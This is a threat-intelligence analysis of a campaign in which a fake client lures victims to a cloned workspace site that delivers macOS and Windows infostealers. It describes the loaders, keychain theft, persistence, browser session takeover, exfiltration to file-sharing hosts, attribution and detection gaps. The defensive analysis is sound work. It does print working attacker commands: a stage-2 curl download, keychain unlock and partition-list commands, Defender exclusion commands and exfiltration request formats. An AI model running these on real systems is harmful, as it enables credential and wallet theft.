# Technical analysis

**Method.** Static analysis with Ghidra 12.2 (via REA 7.0.0), radare2, capstone, LIEF and webcrack, plus custom decoders for the string and config encodings below, and a replay of the exfiltration request with random data (section 6). File hashes are in [`hashes.csv`](hashes.csv).

---

## 1. Delivery

- **Initial contact** was by email from a persona posing as a client (`francisvegas31993@proton.me`, project name Amplix).
- **About four days of normal-looking engagement** came first (7 to 11 December): a real Figma file, scope and pricing discussion, and a scheduled call.
- **The payload step** was an invitation to a shared workspace at `padp[.]app/amplix`.

## 2. Phishing site (`padp.app`)

`padp.app` is a scraped copy of Pad, an AI workspace product from Vendrive, Inc.
- The title matches the Wayback capture of `pad.ai` from 2026-09-04 (`Pad: The multiplayer AI workspace`); the clone reads `Padp: …`.
- The pages were saved with SingleFile on 2026-09-13, the day the domain was registered. The SingleFile headers carry a Moscow-time (UTC+3) browser clock.
- The original footer remains: `© 2026 Vendrive, Inc. d/b/a Padp`.
- `pad.ai` is now listed for sale.

Modifications to the clone:

| Area | Change |
|---|---|
| Branding | A script appends a fourth glyph to the original SVG logo, turning `pad` into `padp` |
| Support | The Intercom and Crisp widgets are suppressed |
| Credentials | `accounts.padp.app` runs a two-step email/password form that POSTs `{email, password}` to `/api/auth/login` |
| OAuth | Google and GitHub sign-in use attacker-registered OAuth clients (see `iocs.csv`) |
| Wallet fingerprinting | An 11.8 KB script detects about 50 browser wallets (EIP-6963 announcements, `window.ethereum` flags, Solana/Bitcoin/Cosmos globals). The result is stored in the `padp_wl` cookie, injected into auth requests by a patched `fetch`, and sent with download telemetry. |
| Install gate | After organisation creation, `/inbox` is blocked by a modal requiring the desktop app. Escape is disabled and the modal re-renders every 2 s. It is released by `?app_setup=complete`. |
| Pairing UI | The WebRTC mDNS (`.local`) host candidate is displayed as a device name |
| Downloads | The visible buttons point to a dead decoy gate. The real links come from `GET /api/download-settings`, and each click is logged to `/api/auth/telemetry/download` with the wallet list. |

## 3. macOS

### 3.1 Loader (`Padp.dmg` → `PadpSetup.app/Contents/MacOS/update716a`)
- **Build:** bundle ID `com.padpsetup.update.716a`, `LSUIElement`, universal Mach-O, Rust. Ad-hoc signed, not notarized. The build path contains `/Users/rentamac/`.
- **Anti-analysis:** `ptrace(PT_DENY_ATTACH)`, a `sysctlbyname` hardware check against a VM list, and `flock` on `/tmp/.sn-loader.lock`. The lock file also stores `pid / phase / timestamp`, which is useful for triage.
- **Config:** `out[i] = enc[i] ^ ((i*17) & 0xff) ^ key[i & 31]`, with four 32-byte keys. It decodes to:
  - panel `https://404padp.apple02cdn.com`
  - stage-2 path `/2303037cfa7a07c3/`
  - staging path `/var/tmp/.<16 hex>.zip`
  - a panel upload token
- **Stage-2 fetch:** `/usr/bin/curl -fL --http1.1 --connect-timeout 10 --max-time 300 -C - -o /tmp/.sn… <url>`
- **Stage-2 decryption:** ChaCha20-Poly1305 with a static key, layout `nonce(12) ‖ ciphertext ‖ tag(16)`. The plaintext is tar.gz.
- **Exfiltration:** an Objective-C `sn_http` module (NSURLSession) computes `X-File-Sha256` and PUTs the archive to `/v1/asset/<id>` with `X-Upload-Token`. User-Agent: `com.apple.SoftwareUpdate/1.0`.
- **Handoff:** the loader re-executes with `--worker` and launches the extracted bundle.

### 3.2 Stealer (`MacClient`, `com.local.v2o2kmrhso`)
- **Build:** Swift, about 55 localisations. Exports `MacClient_main`, `pam_verify_login`, `kc_grab_storage_item` and `sqlite_backup_database`. Runtime flags are named `SONOMA_*`.
- **Credential phishing:** a custom password window with the system lock icon. Input is validated with `pam_start` / `pam_authenticate` / `pam_acct_mgmt` before it is accepted.
- **Keychain access:**
  1. `security unlock-keychain -p <password> login.keychain-db`
  2. `security set-generic-password-partition-list` on the targeted items, so helper apps can read them (for example the browsers' `Safe Storage` keys) without an access prompt
- **Collection:**
  - **Browsers** (closed first):
    - Chromium family: Chrome (all channels), Brave, Edge, Vivaldi, Opera, Opera GX, Arc, Chromium, Yandex, CocCoc
    - Gecko family: Firefox, Zen, Waterfox, LibreWolf
    - from each: cookies, logins and extension storage
  - **AI and developer tools:** Claude Code, Claude Desktop, Codex, ChatGPT desktop, OpenCode, Aider, Continue, Cursor, VS Code, Windsurf, Hugging Face, Ollama, LM Studio, plus a Keychain search for OpenAI and Anthropic entries
  - **Cloud and package credentials:** AWS SSO cache, kubeconfig, gcloud ADC, Docker, Terraform, Vault, `.git-credentials`, `.npmrc`, `.pypirc`, Cargo, Composer, `gh`, Vercel, Netlify, rclone, WireGuard, `ssh-add -L`
  - **Pattern sweep:** AWS, Google, Azure, OpenAI, Anthropic, OpenRouter, GitHub, Slack and Stripe keys, plus JWTs
  - **Other:** clipboard managers (Maccy, Raycast, Alfred, Paste), terminal state and shell history, wallet files, and `system_profiler` output (including Activation Lock status), IOPlatformUUID and public IP
- **After collection:**
  - A decoy "app is damaged" dialog is shown.
  - The embedded `.sysagent.tar.gz` (identical to the decrypted `a-0137723362.bin`) is extracted to `~/Library/Application Support/System/Finder.app`.
  - `lsregister` and `xattr -cr` are run, then the agent is launched.
- **ToxGate:** a Tox client launcher, gated on a 76-character Tox ID. The ID is empty in this build, so the channel is inactive.
- **Language:** an embedded shell comment is in Russian: `# ЯВНЫЙ старт агента после установки…` ("explicit agent start after install").

### 3.3 Persistent agent (fake `Finder.app`, `com.apple.finder.helper`)
- **Build:** C++, ad-hoc signed.
- **Persistence:**
  - LaunchAgent `com.apple.finder.sessionagent.<hex>.<n>` (`Finder c 15`, `RunAtLoad`, `KeepAlive`)
  - `SMAppService` registration with self-repair
  - with root: LaunchDaemon `com.apple.SystemServices`
- **Notification suppression:** `SIGSTOP`/`SIGKILL` sent to `BTMNotificationAgent`, `BackgroundTaskManagementAgent` and `NotificationCenter`
- **FDA lure:** an alert reading `'Finder' lost access to protected data` that deep-links to the Full Disk Access pane. It polls `TCC.db` for the grant.
- **Config and strings:**
  - host, token, campaign (`404padp`) and build (`BLD-029`) are stored as mask/pad pairs
  - 71 further strings use a keyless stream, `out[i] = enc[i] ^ ((31*i - 42) & 0xff)`
- **C2:** JSON `POST /v1/agent/{ping, clip, log, fda-status, regrab-status, ext-deploy-status}` with User-Agent `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36`
- **Commands:**
  - `regrab`, `upload`, `clip`, `clip_stop`, `ping`, `idle`, `uninstall`
  - `script` / `script_b64` / `script_url` (osascript) and file grab
  - `deploy_ext`, `deploy_ledger`, `live_browser`
- **Clipboard:** monitors the pasteboard, tracks `org.nspasteboard.ConcealedType`, and matches BIP39 phrases.
- **Exfiltration** (`FUN_100014204`), in order:
  1. `POST /v1/asset/<id>/init`, then `PUT /v1/asset/<id>`, with `X-Upload-Token` and `X-File-Size`. The ID is `<time>-<pid>-<arc4random>`.
  2. `POST https://tmp0.cc/api/v1/upload` (multipart: `expires=1d`, `maxDownloads=1`, `file=archive.zip`). It keeps `directDownloadUrl`.
  3. `POST https://temp.sh/upload` (multipart: `file=archive.zip`). The reply is a plain-text URL.
  - Steps 2 and 3 use libcurl with an XOR-stored User-Agent claiming Safari 17: `…AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15`.
  - The archive is a password-protected zip. Host, URL and password are reported to the panel.
- **Ingress:** the `script_url` command fetches any URL with the same libcurl GET (fake Safari User-Agent, no cookies), writes it to `/tmp/.cf-fetch-XXXXXX` and runs it with `/usr/bin/osascript`. A helper that special-cases tmp0.cc, temp.sh and filebin.net links is compiled in but has no callers in this build.

### 3.4 FDA module (`Resources/.syscorecache`, built as `/tmp/fda-dylib/libfda.dylib`)
- **ABI:** `fda_module_{abi, probe, prompt, run, tcc_snapshot, tcc_changed}`
- **Collection:**
  - login, metadata and System keychains, plus iPhone backup keychains
  - Safari cookies and history
  - Messages `chat.db`, Notes, Mail, iCloud Drive, AddressBook
  - Desktop, Documents and Downloads, scanned for seed, mnemonic and password keywords
- **OCR:** screenshots are selected from `Photos.sqlite` and processed with `VNRecognizeTextRequest` (accurate mode). BIP39-valid phrases are logged as `BIP39 seed phrase (%d words, checksum ok)` and written to `1_CRITICAL/ALL_SECRETS.txt`.

### 3.5 Browser session relay (`Agent.app`, `com.system.helper`)
- **Delivery:** `browser_agent.tar.gz` from the panel, installed to `/Library/Application Support/System/Agent.app`. Swift, bundles LiveKit (`LiveKitWebRTC`, `RustLiveKitFFI`).
- **Session takeover:**
  1. The victim's Chromium-family profile is copied to `~/.chrome-cdp-profile`.
  2. The browser is launched hidden with `--remote-debugging-port`.
  3. It is driven over CDP: `Page.startScreencast`, `Input.dispatchMouseEvent`, `Input.dispatchKeyEvent`, `Input.insertText`, `Runtime.evaluate`.
- **Streaming:** frames go to a LiveKit room through the relay at `185.193.126.179:8790` (Njalla).
- **Effect:** the operator works inside the victim's authenticated sessions, from the victim's host and IP. MFA and new-device checks are never triggered.
- **Logging:** log strings are in Russian, for example `зритель` (viewer), `команда не разобрана` (command not parsed), `CDP отключился` (CDP disconnected).

## 4. Windows

- **Package:** `Padp-x64-3.1.4.zip` mimics a VS Code install layout. `PadpSetup.exe` is a genuine Microsoft-signed `easinvoker.exe`, which imports `samcli.dll!NetUserGetInfo`.
- **`samcli.dll`** (23 KB, MinGW-w64, compiled 2026-11-28, version info `PadpSetup samcli Helper`):
  - proxies all 36 exports to the original DLL, renamed `samcli2.dll`
  - strings are XOR `0x9d`
  - `DllMain` RC4-decrypts `data\edge.dat`, checks for `MZ`, writes `runtime.exe` under `%LOCALAPPDATA%` and executes it
  - `edge.dat` is padded to about 64 MB (T1027.001); ANY.RUN's free tier rejected the archive on size
- **`runtime.exe`:** an NSIS installer from electron-builder (`padp-setup` 3.1.4, description `Padp Wallet Setup`). The fuses leave `RunAsNode` enabled and ASAR integrity disabled. `bundle.js` respawns Electron as Node to run `dist/worker.js`.
- **`worker.js`:** javascript-obfuscator plus a custom XOR string table, `out[i] = b[i] ^ L[i%16] ^ ((i*13+75)&255)`. Deobfuscated behaviour:
  - **Environment checks:** about 50 analysis-tool process names, VM services and MAC OUIs, sandbox usernames (`WDAGUtilityAccount`, `john doe`), RAM under 2 GiB, C: under 60 GiB, uptime under 10 minutes
  - **Defender exclusions** for its `CurrentDirector` folders and `%TEMP%` (`Add-MpPreference -ExclusionPath`)
  - **Profiling:** IP and geo, OS build, CPU/GPU, installed AV, a 1280x720 screenshot, wallet extensions (MetaMask, Phantom, Coinbase, Trust, OKX and others) and desktop wallets
  - **Reporting:** an HTML `Padp INSTALL LOG` sent to `sharemefile[.]xyz/media/cdn/v1/pulse`
  - **Second stage:** tasking from `/stream/beacon` and a key from `/cipher/key`. It downloads an AES-256-CBC encrypted zip, extracts it with password `123123`, and runs `msiexec /i … /qn /norestart`.
- **Assessment:** a profiling dropper. The operator selects targets by wallet and AV before delivering the final MSI.

## 5. Relationship to public reporting

### Closest family

The macOS stealer core is the toolset Moonlock Lab reported as Sonoma and Jamf Threat Labs as PamStealer (Wavel) in September 2026. The overlap:
- the same exports and helper apps
- the same `PUT /v1/asset/<id>` upload with `X-Upload-Token`
- the same suppression of `BTMNotificationAgent`

The domain from those reports, `apple03cloudstore.com`, no longer resolves. This campaign uses `apple02cdn.com`.

### Has any of this been seen before?

To the best of my knowledge:

| Part of this campaign | What others have already reported | Seen before? |
|---|---|---|
| A fake freelance client who sends a cloned team workspace | Fake AI-tool installers and fake meeting apps are common lures. I couldn't find a report of this one. | Not that I could find |
| A Rust loader that decrypts its next stage with a fixed ChaCha20-Poly1305 key | PamStealer itself started in Rust (Jamf, July 2026), then moved to Swift with a server-side decryption step in the Wavel build (Jamf, September 2026). Other Rust macOS malware also exists: AmnesiaStealer and LawfulRAT. | Rust is not new to this family. A Rust stage with a static key, after the server-side Wavel design, is a change I couldn't find reported. |
| Stealing credentials from AI assistants, code editors and cloud tools | Many 2026 stealers do this, for example MacSync, Djinn and GhostClaw. The Sonoma and PamStealer reports don't mention it. | Only new for this malware family, as far as I can tell |
| Reading screenshots with OCR to find seed phrases | This has been seen on phones: SparkCat (Kaspersky, 2025) and SparkKitty (Check Point, 2026). | Not on macOS, as far as I could find |
| Taking live control of a copied browser profile through Chrome DevTools | Jamf reported the same idea in AmnesiaStealer and LawfulRAT. Both stream over WebSockets and share nothing else with these samples. | The idea is known. I couldn't find it streamed over LiveKit (WebRTC) before. |
| Uploading stolen data to tmp0.cc and temp.sh when the panel is down | I couldn't find a report of this. | Not that I could find |
| A signed `easinvoker.exe` loading a fake `samcli.dll` | DBatLoader abuses `easinvoker.exe` with a different DLL (`netutils.dll`). HijackLibs lists `samcli.dll` as a possible target, but I couldn't find a real attack using it. | Not that I could find |

Sources:
- [Jamf: PamStealer](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [Jamf: PamStealer adapts again (Wavel)](https://www.jamf.com/blog/pamstealer-wavel-macos-infostealer/)
- [Jamf: AmnesiaStealer](https://www.jamf.com/blog/amnesia-stealer-macos-infostealer-clickfix/)
- [Jamf: LawfulRAT](https://www.jamf.com/blog/lawfulrat-macos-rat/)
- [Kaspersky: SparkCat](https://www.kaspersky.com/blog/ios-android-ocr-stealer-sparkcat/52980/)
- [HijackLibs: samcli.dll](https://hijacklibs.net/entries/microsoft/built-in/samcli.html)
- [Zscaler: DBatLoader](https://www.zscaler.com/blogs/security-research/dbatloader-actively-distributing-malwares-targeting-european-businesses)
- [Huntress: MacSync](https://www.huntress.com/blog/macsync-stealer-rat-reverse-engineering)

### The MacSync label

Kaspersky and Tamiza detect the early stages as `MacSync`. That looks like a heuristic name. The MacSync activity Huntress described in July 2026 shares no code markers or infrastructure with these samples:
- a zsh and AppleScript loader
- `dscl . authonly` for the password check
- `/gate` and `/loader/*` paths

### Who is behind it

The Russian-language evidence is:
- a Moscow-time clock in the SingleFile saves
- Russian comments and log strings
- the slang `prokladka`, a relay placed in front of a panel

That fits the Russian-speaking crew publicly linked to Sonoma (Crazy Evil).

## 6. Exfiltration replay

The tmp0.cc and temp.sh requests were reproduced with a short C program:
- it makes the same libcurl calls, form fields, filename and User-Agent as `FUN_100015600`
- it ran as a dedicated user restricted to Tor by nftables
- each service received one zip of random bytes on 2026-12-11

Results:
- **tmp0.cc** returned JSON with `directDownloadUrl: https://tmp0.cc/api/file/<id>/download`, the value the agent forwards to the panel.
- **temp.sh** returned `https://temp.sh/<id>/archive.zip`.
- **Wire format:** a local HTTP/1.1 capture of the same request shows `Transfer-Encoding: chunked` and `Expect: 100-continue`, because of `curl_mime_data_cb` with an unknown size. Full headers are in [`detection.md`](detection.md).

## 7. Detection at submission (2026-12-11)

| Engine | Result |
|---|---|
| Apple XProtect 5377 | 0/5 macOS binaries |
| ClamAV daily 28208 | 0/12 files |
| VirusTotal (first submission) | 13 of 18 files detected by 1 engine or none. Finder agent 0/48, Agent 0/63, `samcli.dll` 0/67, Windows zip 0/66. Per-file results are in [`hashes.csv`](hashes.csv). |
| `yara/padp.yar` | All 8 rules match their targets. 0 false positives on 38 genuine macOS files (including `/System/Library/CoreServices/Finder.app`) and on the genuine Windows and LiveKit binaries. |
